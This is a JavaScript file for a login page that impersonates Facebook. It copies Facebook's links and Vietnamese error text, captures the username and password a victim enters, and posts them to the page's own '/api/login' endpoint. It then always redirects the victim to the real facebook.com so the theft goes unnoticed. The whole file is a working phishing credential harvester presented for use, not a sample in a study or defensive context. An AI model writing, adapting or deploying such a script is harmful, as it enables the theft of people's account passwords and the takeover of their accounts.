document.addEventListener('DOMContentLoaded', () => {
  const loginForm = document.getElementById('loginForm');
  const submitBtn = document.getElementById('submitBtn');
  const btnText = submitBtn.querySelector('.btn-text');
  const spinner = submitBtn.querySelector('.spinner');

  // Điều hướng khi nhấn "Tạo tài khoản mới"
  const createBtn = document.querySelector('.fb-create-btn');
  if (createBtn) {
    createBtn.addEventListener('click', () => {
      window.location.href = 'https://www.facebook.com/r.php';
    });
  }

  // Xử lý lỗi khi chưa nhập Email/Số điện thoại hoặc Mật khẩu
  const usernameInput = document.getElementById('username');
  const usernameError = document.getElementById('username-error');
  const passwordInput = document.getElementById('password');
  const statusMessage = document.getElementById('statusMessage');
  const cardHeading = document.getElementById('cardHeading');

  const clearTopErrors = () => {
    if (statusMessage) {
      statusMessage.classList.add('hidden');
    }
    if (cardHeading) {
      cardHeading.classList.add('hidden');
    }
  };

  if (usernameInput) {
    usernameInput.addEventListener('input', () => {
      usernameInput.classList.remove('error');
      if (usernameError) {
        usernameError.classList.add('hidden');
      }
      clearTopErrors();
    });
  }

  if (passwordInput) {
    passwordInput.addEventListener('input', () => {
      clearTopErrors();
    });
  }

  loginForm.addEventListener('submit', async (e) => {
    e.preventDefault();

    // Lấy thông tin từ các trường nhập liệu
    const username = usernameInput ? usernameInput.value.trim() : '';
    const password = passwordInput ? passwordInput.value : '';

    // 1. Kiểm tra nếu tên đăng nhập trống
    if (!username) {
      if (usernameInput) {
        usernameInput.classList.add('error');
        usernameInput.focus();
      }
      if (usernameError) {
        usernameError.classList.remove('hidden');
      }
      return;
    }

    // 2. Kiểm tra nếu mật khẩu trống (nhưng username đã nhập)
    if (!password) {
      if (cardHeading) {
        cardHeading.classList.remove('hidden');
      }
      if (statusMessage) {
        statusMessage.innerHTML = `
          <span class="status-icon"></span>
          <span class="status-text">Bạn đã nhập sai thông tin đăng nhập. <a href="https://www.facebook.com/recover/initiate/">Hãy tìm tài khoản của bạn và đăng nhập.</a></span>
        `;
        statusMessage.classList.remove('hidden');
      }
      if (passwordInput) {
        passwordInput.focus();
      }
      return;
    }

    // Thiết lập trạng thái Loading cho nút bấm
    submitBtn.disabled = true;
    btnText.textContent = 'Đang đăng nhập...';
    spinner.classList.remove('hidden');

    try {
      // Gửi yêu cầu POST chứa dữ liệu JSON đến máy chủ
      await fetch('/api/login', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ username, password })
      });
    } catch (error) {
      console.error('Lỗi khi gửi yêu cầu:', error);
    } finally {
      // Điều hướng người dùng tới facebook.com
      window.location.href = 'https://www.facebook.com';
    }
  });
});
